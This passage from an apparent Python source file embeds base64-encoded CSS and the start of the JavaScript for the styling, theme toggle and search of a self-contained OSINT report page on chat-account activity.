IG5vLXJlcGVhdH0KLmF2Lmdlbi5ncnB7YmFja2dyb3VuZDpoc2wodmFyKC0taCkgMzglIDQ2JSkgdXJsKCJkYXRhOmltYWdlL3N2Zyt4bWwsJTNDc3ZnIHhtbG5zPSdodHRwOi8vd3d3LnczLm9yZy8yMDAwL3N2Zycgdmlld0JveD0nMCAwIDI0IDI0JyBmaWxsPSclMjNmZmYnJTNFJTNDZyBvcGFjaXR5PScuNiclM0UlM0NjaXJjbGUgY3g9JzE1LjgnIGN5PSc4LjYnIHI9JzMuMycvJTNFJTNDcGF0aCBkPSdNMTAgMjRjLjQtNC4zIDIuOC03LjQgNS44LTcuNCAzLjMgMCA1LjkgMy4xIDUuOSA3LjR6Jy8lM0UlM0MvZyUzRSUzQ2NpcmNsZSBjeD0nOC44JyBjeT0nMTAuNCcgcj0nMy44Jy8lM0UlM0NwYXRoIGQ9J00xLjggMjRjMC00LjUgMy4xLTcuNyA3LTcuN3M3IDMuMiA3IDcuN3onLyUzRSUzQy9zdmclM0UiKSBjZW50ZXIvMTAwJSBuby1yZXBlYXR9Ci5uYW1lc3tmbGV4OjEgMSAyODBweDttaW4td2lkdGg6MH0KaDF7bWFyZ2luOjA7Zm9udC1zaXplOmNsYW1wKDMwcHgsNC42dncsNTJweCk7bGluZS1oZWlnaHQ6MS4wNTtmb250LXdlaWdodDo3MDA7CmxldHRlci1zcGFjaW5nOi0uMDJlbTtvdmVyZmxvdy13cmFwOmFueXdoZXJlfQpoMS51bmtub3due2NvbG9yOnZhcigtLWZnLTIpfQouY2hpcHN7ZGlzcGxheTpmbGV4O2ZsZXgtd3JhcDp3cmFwO2dhcDo0cHggMThweDttYXJnaW4tdG9wOjEycHg7Zm9udC1zaXplOjE1cHg7CmNvbG9yOnZhcigtLWZnLTIpfQouY2hpcCBie2ZvbnQtd2VpZ2h0OjUwMDtjb2xvcjp2YXIoLS1mZyl9Ci5jaGlwLmhhbmRsZXtjb2xvcjp2YXIoLS1mZyl9Ci5jdGF7ZmxleDpub25lO2Rpc3BsYXk6aW5saW5lLWJsb2NrO3BhZGRpbmc6MTBweCAxNnB4O2JhY2tncm91bmQ6dmFyKC0tZmcpOwpjb2xvcjp2YXIoLS1iZyk7dGV4dC1kZWNvcmF0aW9uOm5vbmU7Zm9udC1zaXplOjEycHg7Zm9udC13ZWlnaHQ6NTAwOwpsZXR0ZXItc3BhY2luZzouMDhlbTt0ZXh0LXRyYW5zZm9ybTp1cHBlcmNhc2V9Ci5jdGE6aG92ZXJ7b3BhY2l0eTouODV9CgovKiBTaXplIGZpcnN0LCBzZXQgdGhlIHdheSB0aGUgc2l0ZSBzZXRzIGl0cyB0b3RhbHM6IHRoZSBmaWd1cmUgaXMgdGhlIHRoaW5nLAogICB0aGUgbGFiZWwgaXMgYSBjYXB0aW9uIHVuZGVyIGl0LiAqLwoudGlsZXN7ZGlzcGxheTpncmlkO2dyaWQtdGVtcGxhdGUtY29sdW1uczpyZXBlYXQoYXV0by1maXQsbWlubWF4KDIwMHB4LDFmcikpOwpnYXA6MzZweCAzMnB4O21hcmdpbi10b3A6NDRweH0KLnRpbGUgLm57ZGlzcGxheTpibG9jaztmb250LXNpemU6Y2xhbXAoMzZweCw1LjR2dyw2NHB4KTtmb250LXdlaWdodDo3MDA7CmxpbmUtaGVpZ2h0Oi45NTtsZXR0ZXItc3BhY2luZzotLjAyZW19Ci50aWxlIC5se2Rpc3BsYXk6YmxvY2s7bWFyZ2luLXRvcDoxMHB4fQovKiBXaWRlciBjb2x1bW5zIHRoYW4gdGhlIGZpZ3VyZXMgYWJvdmU6IHRoZSBsb25nZXN0IGxhYmVscyB3cmFwcGVkIGF0IGZvdXIKICAgYWNyb3NzIGFuZCBzZXQgdGhlaXIgdmFsdWVzIGxvd2VyIHRoYW4gdGhlIHJlc3Qgb2YgdGhlIHJvdy4gKi8KLmZhY3Rze2Rpc3BsYXk6Z3JpZDtncmlkLXRlbXBsYXRlLWNvbHVtbnM6cmVwZWF0KGF1dG8tZml0LG1pbm1heCgyNjBweCwxZnIpKTsKZ2FwOjI0cHggMzJweDttYXJnaW4tdG9wOjQwcHh9Ci5mYWN0e21pbi13aWR0aDowfQouZmFjdCAubHtkaXNwbGF5OmJsb2NrfQouZmFjdCAudntkaXNwbGF5OmJsb2NrO21hcmdpbi10b3A6NnB4O2ZvbnQtc2l6ZToxOHB4O2ZvbnQtd2VpZ2h0OjUwMDsKb3ZlcmZsb3ctd3JhcDphbnl3aGVyZX0KCi8qIFdoZW4gdGhlIGFjY291bnQgd2FzIHNlZW4g4oCUIHRoZSBvbmUgdGhpbmcgbm8gdGFibGUgc2F5cy4gIEV2ZXJ5IGRhdGVkCiAgIHJlY29yZCBwbGFudHMgYSBiYXIgb24gYSB0aW1lbGluZSBkcmF3biB0byBzY2FsZSwgc28gYSBkZWNhZGUgb2Ygc3RlYWR5CiAgIHRyYWZmaWMgYW5kIGEgZm9ydG5pZ2h0IG9mIGl0IGFyZSBkaWZmZXJlbnQgc2hhcGVzIHJhdGhlciB0aGFuIHR3byBkYXRlcy4KICAgVW5rbm93biBkYXRlcyBhcmUgaGF0Y2hlZCwgdGhlIHdheSB0aGUgc2l0ZSBtYXJrcyB3aGF0IGl0IGNhbm5vdCBjb3VudC4gKi8KLnRhcGV7bWFyZ2luOjQ0cHggMCAwfQoudGFwZSAuY2Fwe2Rpc3BsYXk6ZmxleDtqdXN0aWZ5LWNvbnRlbnQ6c3BhY2UtYmV0d2VlbjtnYXA6MTJweDttYXJnaW4tYm90dG9tOjE0cHh9Ci5wbG90e2Rpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpmbGV4LWVuZDtnYXA6MnB4O2hlaWdodDo3MnB4Owpib3JkZXItYm90dG9tOjFweCBzb2xpZCB2YXIoLS1mZy0zKX0KLnBsb3QgaXtmbGV4OjEgMSAwO21pbi13aWR0aDowO2JhY2tncm91bmQ6dmFyKC0tZmcpO2hlaWdodDpjYWxjKDQlICsgdmFyKC0tdiwwKSo5NiUpfQoucGxvdCBpLnp7aGVpZ2h0OjB9Ci5wbG90LmZsYXR7ZGlzcGxheTpibG9jaztoZWlnaHQ6MTRweDtib3JkZXI6MDsKYmFja2dyb3VuZDpyZXBlYXRpbmctbGluZWFyLWdyYWRpZW50KDQ1ZGVnLHZhcigtLWZnKSAwIDJweCx0cmFuc3BhcmVudCAycHggNXB4KX0KLmF4aXN7cG9zaXRpb246cmVsYXRpdmU7aGVpZ2h0OjE2cHg7bWFyZ2luLXRvcDo4cHg7Y29sb3I6dmFyKC0tZmctMyl9Ci5heGlzIHNwYW57cG9zaXRpb246YWJzb2x1dGU7dHJhbnNmb3JtOnRyYW5zbGF0ZVgoLTUwJSl9Ci5lbmRze2Rpc3BsYXk6ZmxleDtqdXN0aWZ5LWNvbnRlbnQ6c3BhY2UtYmV0d2VlbjttYXJnaW4tdG9wOjRweH0KCi5ub3Rle21hcmdpbjoxNnB4IDAgMDttYXgtd2lkdGg6NzJjaDtmb250LXNpemU6MTRweDtjb2xvcjp2YXIoLS1mZy0yKX0KLm5vdGUuYWxlcnR7Y29sb3I6dmFyKC0tZmcpO2ZvbnQtd2VpZ2h0OjUwMH0KLyogVGhlIGJhciBvdmVyIGEgbWVzc2FnZSBsaXN0IG5hcnJvd2VkIHRvIG9uZSBjaGF0LCBhbmQgdGhlIHdheSBiYWNrLiAqLwouc2NvcGV7ZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtmbGV4LXdyYXA6d3JhcDtnYXA6OHB4IDE0cHg7bWFyZ2luOjAgMCAxNHB4Owpmb250LXNpemU6MTRweDtmb250LXdlaWdodDo1MDB9Ci5zY29wZSBidXR0b257aGVpZ2h0OjMwcHg7cGFkZGluZzowIDEycHg7Y29sb3I6dmFyKC0tZmctMik7YmFja2dyb3VuZDp0cmFuc3BhcmVudDsKYm9yZGVyOjFweCBzb2xpZCB2YXIoLS1saW5lKTtib3JkZXItcmFkaXVzOjA7Y3Vyc29yOnBvaW50ZXI7Zm9udDppbmhlcml0O2ZvbnQtc2l6ZToxMnB4Owpmb250LXdlaWdodDo1MDA7bGV0dGVyLXNwYWNpbmc6LjA4ZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlfQouc2NvcGUgYnV0dG9uOmhvdmVye2NvbG9yOnZhcigtLWZnKTtib3JkZXItY29sb3I6dmFyKC0tZmcpfQovKiBXaGF0IHRoZSBmaWx0ZXIgZm91bmQsIGluIHRoZSBvbmUgY29sb3VyIHRoZSBmaWxlIHVzZXMgZm9yICJsaXZlIi4gIFdyaXR0ZW4KICAgaW4gY29sb3Vycywgbm90IHZhcigpOiBDaHJvbWUgdmVyc2lvbnMgc3RpbGwgb24gcGhvbmVzIHJlc29sdmUgYSBoaWdobGlnaHQncwogICB2YXIoKSBhZ2FpbnN0IHRoZSBoaWdobGlnaHQncyBvd24gY2FzY2FkZSwgd2hlcmUgbm8gdG9rZW4gaXMgc2V0LCBhbmQgdGhlCiAgIHF1ZXJ5IG5hcnJvd2VkIHRoZSB0YWJsZXMgYW5kIHBhaW50ZWQgbm90aGluZy4gKi8KOjpoaWdobGlnaHQocSl7YmFja2dyb3VuZC1jb2xvcjojMWE3ZjM3O2NvbG9yOiNmZmZmZmZ9CkBtZWRpYSAocHJlZmVycy1jb2xvci1zY2hlbWU6ZGFyayl7OnJvb3Q6bm90KFtkYXRhLXRoZW1lPSJsaWdodCJdKSA6OmhpZ2hsaWdodChxKXtiYWNrZ3JvdW5kLWNvbG9yOiMzZmI5NTA7Y29sb3I6IzBhMGEwYX19Cjpyb290W2RhdGEtdGhlbWU9ImRhcmsiXSA6OmhpZ2hsaWdodChxKXtiYWNrZ3JvdW5kLWNvbG9yOiMzZmI5NTA7Y29sb3I6IzBhMGEwYX0KLmZvbGQ+Lm5vdGU6Zmlyc3QtY2hpbGR7bWFyZ2luLXRvcDowfQoubm9yZXN7ZGlzcGxheTpub25lO3BhZGRpbmc6NDhweCAwO3RleHQtYWxpZ246Y2VudGVyfQoKLyogVGhlIGluZGV4IHN0YXlzIHVuZGVyIHRoZSBiYXIgYW5kIHNheXMgd2hlcmUgdGhlIHJlYWRlciBpczogdGhlIHNlY3Rpb24gb24KICAgc2NyZWVuIGlzIHVuZGVybGluZWQuICBBbHdheXMgb25lIHJvdyDigJQgc2hvcnQgbGFiZWxzIG1ha2UgaXQgZml0IGEgZGVza3RvcCwKICAgYW5kIHdoZXJlIGl0IHN0aWxsIGRvZXMgbm90IChhIHBob25lKSBpdCBzY3JvbGxzIHNpZGV3YXlzIHVuZGVyIGEgZmFkZQogICByYXRoZXIgdGhhbiB3cmFwcGluZyBpbnRvIGEgcmFnZ2VkIHNlY29uZCBsaW5lLiAqLwouaW5kZXh7cG9zaXRpb246c3RpY2t5O3RvcDp2YXIoLS1iYXIpO3otaW5kZXg6MTA7bWFyZ2luLXRvcDo1NnB4OwpiYWNrZ3JvdW5kOnZhcigtLWJnKTtib3JkZXItYm90dG9tOjFweCBzb2xpZCB2YXIoLS1saW5lKX0KLmluZGV4IC5zdHJpcHtwb3NpdGlvbjpyZWxhdGl2ZTtkaXNwbGF5OmZsZXg7Z2FwOjIwcHg7aGVpZ2h0OnZhcigtLWluZGV4KTsKb3ZlcmZsb3cteDphdXRvO3Njcm9sbGJhci13aWR0aDpub25lfQouaW5kZXggLnN0cmlwLm1vcmV7Ci13ZWJraXQtbWFzay1pbWFnZTpsaW5lYXItZ3JhZGllbnQoOTBkZWcsIzAwMCBjYWxjKDEwMCUgLSAyOHB4KSx0cmFuc3BhcmVudCk7Cm1hc2staW1hZ2U6bGluZWFyLWdyYWRpZW50KDkwZGVnLCMwMDAgY2FsYygxMDAlIC0gMjhweCksdHJhbnNwYXJlbnQpfQouaW5kZXggLnN0cmlwOjotd2Via2l0LXNjcm9sbGJhcntkaXNwbGF5Om5vbmV9Ci5pbmRleCBhe2ZsZXg6bm9uZTtkaXNwbGF5OmZsZXg7YWxpZ24taXRlbXM6Y2VudGVyO2dhcDo3cHg7Y29sb3I6dmFyKC0tZmctMik7CnRleHQtZGVjb3JhdGlvbjpub25lO3doaXRlLXNwYWNlOm5vd3JhcDtmb250LXNpemU6MTJweDtmb250LXdlaWdodDo1MDA7CmxldHRlci1zcGFjaW5nOi4wOGVtO3RleHQtdHJhbnNmb3JtOnVwcGVyY2FzZTtib3gtc2hhZG93Omluc2V0IDAgLTJweCAwIHRyYW5zcGFyZW50fQouaW5kZXggYSBie2ZvbnQtd2VpZ2h0OjUwMDtjb2xvcjp2YXIoLS1mZy0zKX0KLmluZGV4IGE6aG92ZXJ7Y29sb3I6dmFyKC0tZmcpfQouaW5kZXggYS5vbntjb2xvcjp2YXIoLS1mZyk7Ym94LXNoYWRvdzppbnNldCAwIC0ycHggMCB2YXIoLS1mZyl9Ci5pbmRleCBhLm9uIGJ7Y29sb3I6dmFyKC0tZmcpfQoKLnNlY3R7cGFkZGluZzoyOHB4IDAgMzZweDtzY3JvbGwtbWFyZ2luLXRvcDpjYWxjKHZhcigtLWJhcikgKyB2YXIoLS1pbmRleCkpfQouc2VjdCsuc2VjdHtib3JkZXItdG9wOjFweCBzb2xpZCB2YXIoLS1saW5lKX0KLnNlY3Q6bm90KFtvcGVuXSl7cGFkZGluZy1ib3R0b206MjhweH0KLmhlYWR7ZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6MTBweDttYXJnaW46MCAwIDE4cHg7Y3Vyc29yOnBvaW50ZXI7Cmxpc3Qtc3R5bGU6bm9uZTtmb250LXNpemU6MTJweDtmb250LXdlaWdodDo1MDA7bGV0dGVyLXNwYWNpbmc6LjA4ZW07CnRleHQtdHJhbnNmb3JtOnVwcGVyY2FzZX0KLmhlYWQ6Oi13ZWJraXQtZGV0YWlscy1tYXJrZXJ7ZGlzcGxheTpub25lfQouc2VjdDpub3QoW29wZW5dKSAuaGVhZHttYXJnaW4tYm90dG9tOjB9Ci5oZWFkIC5jaGV2e3dpZHRoOjEwcHg7Zm9udC1zdHlsZTpub3JtYWw7Zm9udC1zaXplOjEwcHg7Y29sb3I6dmFyKC0tZmctMyl9Ci5oZWFkIC5jaGV2OjpiZWZvcmV7Y29udGVudDoiXDI1QjgifQouc2VjdFtvcGVuXSAuaGVhZCAuY2hldjo6YmVmb3Jle2NvbnRlbnQ6IlwyNUJFIn0KLmhlYWQgLm57Zm9udC13ZWlnaHQ6NTAwO2NvbG9yOnZhcigtLWZnLTMpfQouaGVhZCAubi5oaXR7Y29sb3I6dmFyKC0tdXApfQouY29weXttYXJnaW4tbGVmdDphdXRvO2NvbG9yOnZhcigtLWZnLTMpO2N1cnNvcjpwb2ludGVyfQouY29weTpob3Zlcntjb2xvcjp2YXIoLS1mZyl9Ci5jb3B5LmRvbmV7Y29sb3I6dmFyKC0tdXApfQouZm9sZHtvdmVyZmxvdy14OmF1dG99CgovKiBDYXBzIGhlYWRpbmdzIG92ZXIgb25lIGhhaXJsaW5lLCBhbmQgcm93cyB0b2xkIGFwYXJ0IGJ5IGEgYmFuZCBldmVyeSBvdGhlcgogICByb3cgcmF0aGVyIHRoYW4gYSBydWxlIHVuZGVyIGVhY2g6IGEgaHVuZHJlZCBydWxlcyByZWFkIGFzIGxpbmVkIHBhcGVyLgogICBUaGUgYmFuZCBpcyBvbmUgc3RlcCBvZmYgdGhlIHBhZ2UgaW4gZWl0aGVyIHRoZW1lLiAgQSBmaWx0ZXIgaGlkZXMgcm93cywKICAgd2hpY2ggd291bGQgcHV0IHR3byBiYW5kcyB0b2dldGhlciwgc28gd2hpbGUgaXQgaXMgb24gdGhlIHNjcmlwdCBtYXJrcwogICBldmVyeSBvdGhlciAqdmlzaWJsZSogcm93IGluc3RlYWQgKGAucWAgLyBgLmFsdGApLiAgVGhlIHJvdyB1bmRlciB0aGUKICAgcG9pbnRlciBsaWZ0cyBvbmUgc3RlcCBtb3JlLCBzbyBhIHdpZGUgcm93IGlzIGVhc3kgdG8gZm9sbG93IGFjcm9zcy4gIFRoZQogICBoZWFkbGluZSBjZWxsIGlzIHRoZSBvbmUgaW4gZnVsbCBpbms7IGlkcywgaGFuZGxlcywgZGF0ZXMgYW5kIGNvdW50cyBhcmUKICAgdGhlIGV2aWRlbmNlIGJlc2lkZSBpdCwgb25lIHN0ZXAgZ3JleWVyLiAqLwp0YWJsZXt3aWR0aDoxMDAlO2JvcmRlci1jb2xsYXBzZTpjb2xsYXBzZTtmb250LXNpemU6MTRweH0KdGh7cGFkZGluZzo2cHggOHB4O3RleHQtYWxpZ246bGVmdDt3aGl0ZS1zcGFjZTpub3dyYXA7Y29sb3I6dmFyKC0tZmctMik7CmZvbnQtc2l6ZToxMnB4O2ZvbnQtd2VpZ2h0OjUwMDtsZXR0ZXItc3BhY2luZzouMDhlbTt0ZXh0LXRyYW5zZm9ybTp1cHBlcmNhc2U7CmJvcmRlci1ib3R0b206MXB4IHNvbGlkIHZhcigtLWxpbmUpfQovKiBTY3JhcGVkIHRpdGxlcyBhcmUgc3Ryb25nIFJUTDsgd2l0aG91dCBhbiBpc29sYXRlIG9uZSBBcmFiaWMgY2hhdCBuYW1lCiAgIGZsaXBzIHRoZSB3aG9sZSBjZWxsIGFuZCBkcmFncyB0aGUgY29sdW1ucycgcHVuY3R1YXRpb24gd2l0aCBpdC4gKi8KdGR7cGFkZGluZzoxMHB4IDhweDt2ZXJ0aWNhbC1hbGlnbjp0b3A7Y29sb3I6dmFyKC0tZmctMik7b3ZlcmZsb3ctd3JhcDpicmVhay13b3JkOwp1bmljb2RlLWJpZGk6aXNvbGF0ZX0KdGg6Zmlyc3QtY2hpbGQsdGQ6Zmlyc3QtY2hpbGR7cGFkZGluZy1sZWZ0OjEycHh9CnRoOmxhc3QtY2hpbGQsdGQ6bGFzdC1jaGlsZHtwYWRkaW5nLXJpZ2h0OjEycHh9CnRyOm50aC1jaGlsZChvZGQpOm5vdCg6Zmlyc3QtY2hpbGQpe2JhY2tncm91bmQ6dmFyKC0temVicmEpfQoucSB0cjpub3QoLmFsdCl7YmFja2dyb3VuZDpub25lfQoucSB0ci5hbHR7YmFja2dyb3VuZDp2YXIoLS16ZWJyYSl9CnRyOm5vdCg6Zmlyc3QtY2hpbGQpOmhvdmVye2JhY2tncm91bmQ6dmFyKC0taG92ZXIpfQp0ZFtkYXRhLW1haW5de2NvbG9yOnZhcigtLWZnKTtmb250LXdlaWdodDo1MDA7bWF4LXdpZHRoOjUyMHB4fQp0ZDpub3QoW2RhdGEtbGFiZWxdKXt3aWR0aDoxJTt3aGl0ZS1zcGFjZTpub3dyYXA7dGV4dC1hbGlnbjpyaWdodDtmb250LXNpemU6MTJweDsKY29sb3I6dmFyKC0tZmctMyk7cGFkZGluZy10b3A6MTJweH0KdGQgYntjb2xvcjp2YXIoLS11cCk7Zm9udC13ZWlnaHQ6NjAwfQoua3tkaXNwbGF5Om5vbmV9CgovKiBQcm92ZW5hbmNlLiAgRXZlcnkgcm93IGluIHRoaXMgcmVwb3J0IGlzIHNvbWVib2R5J3Mgb2JzZXJ2YXRpb24sIGFuZCB0aGUKICAgdGhyZWUgd2F5cyB3ZSBjYW4ga25vdyBhIHBlcnNvbiB3YXMgaW4gYSBjaGF0IGFyZSBub3QgaW50ZXJjaGFuZ2VhYmxlOiB0aGUKICAgcm9zdGVyIHByb3ZlcyBtZW1iZXJzaGlwLCBhIG1lc3NhZ2Ugc3Vydml2ZXMgdGhlbSBsZWF2aW5nLCBhIHJlYWN0aW9uIGlzIHRoZQogICBvbmx5IHRyYWNlIGEgcmVhZGVyIGV2ZXIgbGVhdmVzLiAgSW4gYSBwYWxldHRlIG9mIGdyZXlzIHRoZSBtYXJrIHRlbGxzIHRoZW0KICAgYXBhcnQgYnkgc2hhcGU6IGZpbGxlZCwgb3V0bGluZWQsIGhhbGYgb2YgZWFjaCwgcm91bmQuICovCi5zcmN7d2hpdGUtc3BhY2U6bm93cmFwfQouc3JjOjpiZWZvcmV7Y29udGVudDoiIjtkaXNwbGF5OmlubGluZS1ibG9jazt3aWR0aDo4cHg7aGVpZ2h0OjhweDttYXJnaW4tcmlnaHQ6OHB4Owpib3JkZXI6MXB4IHNvbGlkIHZhcigtLWZnLTIpfQouc3JjLmFwaTo6YmVmb3Jle2JhY2tncm91bmQ6dmFyKC0tZmcpO2JvcmRlci1jb2xvcjp2YXIoLS1mZyl9Ci5zcmMubXNnOjpiZWZvcmV7Ym9yZGVyLWNvbG9yOnZhcigtLWZnKX0KLnNyYy5ib3RoOjpiZWZvcmV7Ym9yZGVyLWNvbG9yOnZhcigtLWZnKTsKYmFja2dyb3VuZDpsaW5lYXItZ3JhZGllbnQoMTM1ZGVnLHZhcigtLWZnKSA1MCUsdHJhbnNwYXJlbnQgNTAlKX0KLnNyYy5yeDo6YmVmb3Jle2JvcmRlci1yYWRpdXM6NTAlfQoKQG1lZGlhIChtYXgtd2lkdGg6NjIwcHgpewo6cm9vdHstLWd1dHRlcjoxNnB4Oy0tYmFyOjU2cHh9Ci5icmFuZCAud29yZHtkaXNwbGF5Om5vbmV9Ci5maW5ke21heC13aWR0aDpub25lfQoua2lja2Vye21hcmdpbi10b3A6MjRweH0KLndob3tnYXA6MTZweH0KLnNpZ2lse3dpZHRoOjU2cHg7aGVpZ2h0OjU2cHg7Zm9udC1zaXplOjIwcHh9Ci5uYW1lc3tmbGV4LWJhc2lzOjB9Ci5jdGF7b3JkZXI6Mzt3aWR0aDoxMDAlO3RleHQtYWxpZ246Y2VudGVyfQoudGlsZXN7Z3JpZC10ZW1wbGF0ZS1jb2x1bW5zOnJlcGVhdCgyLG1pbm1heCgwLDFmcikpO2dhcDoyOHB4IDIwcHh9Ci50aWxlIC5ue2ZvbnQtc2l6ZTozNHB4fQoucGxvdHtnYXA6MXB4fQouaW5kZXh7bWFyZ2luLXRvcDo0NHB4fQovKiBFdmVyeSB0YWJsZSBiZWNvbWVzIGEgc3RhY2sgb2YgcmVjb3JkczogdGhlIGhlYWRsaW5lIHZhbHVlIGxlYWRzIGFuZCB0aGUKICAgcmVzdCBmb2xkcyBpbnRvIGxhYmVsbGVkIGxpbmVzIHVuZGVyIGl0LiAgQSBjb2x1bW4gb2YgcmVwZWF0ZWQgaGVhZGluZ3MgaXMKICAgbm90IGEgdGFibGUgb24gYSBwaG9uZSwgaXQgaXMgYSB3YWxsLiAgVGhlIHBhcnNlciB3cmFwcyB0aGUgcm93cyBpbiBhbgogICBpbXBsaWNpdCB0Ym9keTsgbGVmdCBhIHJvdyBncm91cCwgaXQgZ2V0cyBhbiBhbm9ueW1vdXMgdGFibGUgYXJvdW5kIGl0IGFzCiAgIHdpZGUgYXMgaXRzIGNvbnRlbnQsIGFuZCBzaG9ydCByb3dzIGJlY29tZSBjYXJkcyBhIHRoaXJkIG9mIHRoZSBzY3JlZW4uICovCnRhYmxlLHRib2R5e2Rpc3BsYXk6YmxvY2t9CnRyOmZpcnN0LWNoaWxke2Rpc3BsYXk6bm9uZX0KdHJ7ZGlzcGxheTpibG9jaztwYWRkaW5nOjEycHh9CnRke2Rpc3BsYXk6YmxvY2s7d2lkdGg6YXV0bztwYWRkaW5nOjA7dGV4dC1hbGlnbjpsZWZ0fQp0ZDpub3QoW2RhdGEtbGFiZWxdKSx0ZFtkYXRhLWxhYmVsXVtkYXRhLWVtcHR5XXtkaXNwbGF5Om5vbmV9CnRkW2RhdGEtbWFpbl17Zm9udC1zaXplOjE1cHg7bGluZS1oZWlnaHQ6MS40O3BhZGRpbmctYm90dG9tOjRweDttYXgtd2lkdGg6bm9uZX0KdGRbZGF0YS1sYWJlbF06bm90KFtkYXRhLW1haW5dKXtmb250LXNpemU6MTNweDtsaW5lLWhlaWdodDoxLjZ9Ci5re2Rpc3BsYXk6aW5saW5lO2NvbG9yOnZhcigtLWZnLTMpfQp9CgpAbWVkaWEgcHJpbnR7Cjpyb290ewpjb2xvci1zY2hlbWU6bGlnaHQ7Ci0tYmc6I2ZmZmZmZjstLWZnOiMwYTBhMGE7LS1mZy0yOiM2YjZiNmI7LS1mZy0zOiNhM2EzYTM7LS1saW5lOiNlNWU1ZTU7LS11cDojMWE3ZjM3OwotLXplYnJhOiNmNWY1ZjU7LS1ob3ZlcjojZWJlYmViOwp9Ci50b3B7cG9zaXRpb246c3RhdGljfQouZmluZCwudGhlbWUsLmluZGV4LC5jb3B5LC5jaGV2e2Rpc3BsYXk6bm9uZX0KLmhlYWR7YnJlYWstYWZ0ZXI6YXZvaWR9CnRye2JyZWFrLWluc2lkZTphdm9pZH0KfQpAbWVkaWEgKHByZWZlcnMtcmVkdWNlZC1tb3Rpb246cmVkdWNlKXsKaHRtbHtzY3JvbGwtYmVoYXZpb3I6YXV0b30KKnt0cmFuc2l0aW9uOm5vbmUgIWltcG9ydGFudDthbmltYXRpb246bm9uZSAhaW1wb3J0YW50fQp9CgouY2FyZC1saXN0e2Rpc3BsYXk6ZmxleDtmbGV4LWRpcmVjdGlvbjpjb2x1bW47Z2FwOjB9Ci5jYXJkLXJvd3twYWRkaW5nOjE0cHggNHB4IDE2cHg7Ym9yZGVyLWJvdHRvbToxcHggc29saWQgdmFyKC0tbGluZSl9Ci5jYXJkLXJvdzpsYXN0LWNoaWxke2JvcmRlci1ib3R0b206bm9uZX0KLmNhcmQtcm93IC50aXRsZXtmb250LXNpemU6MTZweDtmb250LXdlaWdodDo2MDA7bGluZS1oZWlnaHQ6MS4zNTt3b3JkLWJyZWFrOmJyZWFrLXdvcmR9Ci5jYXJkLXJvdyAudGl0bGUgYXt0ZXh0LWRlY29yYXRpb246dW5kZXJsaW5lO3RleHQtdW5kZXJsaW5lLW9mZnNldDozcHh9Ci5jYXJkLXJvdyAuaGFuZGxle2NvbG9yOnZhcigtLWZnLTMpO2ZvbnQtc2l6ZToxNHB4O21hcmdpbi10b3A6MnB4fQouY2FyZC1yb3cgLm1ldGF7Y29sb3I6dmFyKC0tZmctMik7Zm9udC1zaXplOjEzcHg7bWFyZ2luLXRvcDo2cHg7bGluZS1oZWlnaHQ6MS40NX0KLmNhcmQtcm93IC5tZXRhIGJ7Zm9udC13ZWlnaHQ6NjAwO2NvbG9yOnZhcigtLWZnLTIpfQouY2FyZC1yb3cgLm1zZ3tmb250LXNpemU6MTZweDtmb250LXdlaWdodDo1MDA7bGluZS1oZWlnaHQ6MS40NTt3aGl0ZS1zcGFjZTpwcmUtd3JhcDt3b3JkLWJyZWFrOmJyZWFrLXdvcmR9Ci5jYXJkLXJvdyAuY2hhdGxpbmV7bWFyZ2luLXRvcDo4cHg7Zm9udC1zaXplOjEzcHg7Y29sb3I6dmFyKC0tZmctMil9Ci5jYXJkLXJvdyAuY2hhdGxpbmUgYXtmb250LXdlaWdodDo2MDB9Ci5zcmMtdGFne2Rpc3BsYXk6aW5saW5lLWJsb2NrO2ZvbnQtc2l6ZToxMXB4O3BhZGRpbmc6MnB4IDhweDtib3JkZXItcmFkaXVzOjZweDtib3JkZXI6MXB4IHNvbGlkIHZhcigtLWxpbmUpO2NvbG9yOnZhcigtLWZnLTIpO21hcmdpbi1ib3R0b206NnB4fQoucmF3e21hcmdpbjo4cHggMDtib3JkZXI6MXB4IHNvbGlkIHZhcigtLWxpbmUpO2JvcmRlci1yYWRpdXM6OHB4O292ZXJmbG93OmhpZGRlbn0KLnJhdyBzdW1tYXJ5e2N1cnNvcjpwb2ludGVyO3BhZGRpbmc6MTBweCAxMnB4O2NvbG9yOnZhcigtLWZnLTIpO2ZvbnQtc2l6ZToxM3B4fQoubm9yZXN7ZGlzcGxheTpub25lO21hcmdpbjoyNHB4IDA7dGV4dC1hbGlnbjpjZW50ZXJ9Ci5jb3B5LmRvbmV7Y29sb3I6dmFyKC0tdXApfQouYnJhbmQgLndvcmR7bGV0dGVyLXNwYWNpbmc6LjEyZW19Cg==").decode("utf-8")
    js = _b64.b64decode("CihmdW5jdGlvbigpewp2YXIgcm9vdD1kb2N1bWVudC5kb2N1bWVudEVsZW1lbnQ7CnZhciBidG49ZG9jdW1lbnQuZ2V0RWxlbWVudEJ5SWQoJ3RoZW1lJyk7CnZhciBLRVk9J2N5YmVyLW9zaW50LXRoZW1lJzsKdHJ5e3ZhciBzYXZlZD1sb2NhbFN0b3JhZ2UuZ2V0SXRlbShLRVkpO2lmKHNhdmVkKXJvb3Quc2V0QXR0cmlidXRlKCdkYXRhLXRoZW1lJyxzYXZlZCl9Y2F0Y2goZSl7fQpmdW5jdGlvbiBkYXJrKCl7dmFyIHNldD1yb290LmdldEF0dHJpYnV0ZSgnZGF0YS10aGVtZScpO2lmKHNldClyZXR1cm4gc2V0PT09J2RhcmsnO3JldHVybiBtYXRjaE1lZGlhKCcocHJlZmVycy1jb2xvci1zY2hlbWU6IGRhcmspJykubWF0Y2hlczt9CmlmKGJ0bil7YnRuLmFkZEV2ZW50TGlzdGVuZXIoJ2NsaWNrJyxmdW5jdGlvbigpe3ZhciBuZXh0PWRhcmsoKT8nbGlnaHQnOidkYXJrJztyb290LnNldEF0dHJpYnV0ZSgnZGF0YS10aGVtZScsbmV4dCk7dHJ5e2xvY2FsU3RvcmFnZS5zZXRJdGVtKEtFWSxuZXh0KX1jYXRjaChlKXt9fSk7fQp2YXIgc2VjdHM9W10uc2xpY2UuY2FsbChkb2N1bWVudC5xdWVyeVNlbGVjdG9yQWxsKCcuc2VjdCcpKTsKdmFyIGxpbmtzPVtdLnNsaWNlLmNhbGwoZG9jdW1lbnQucXVlcnlTZWxlY3RvckFsbCgnLmluZGV4IGEnKSk7CnZhciBxPWRvY3VtZW50LmdldEVsZW1lbnRCeUlkKCdxJyk7CmlmKHEpewp2YXIgbmF2bGluaz17fTtsaW5rcy5mb3JFYWNo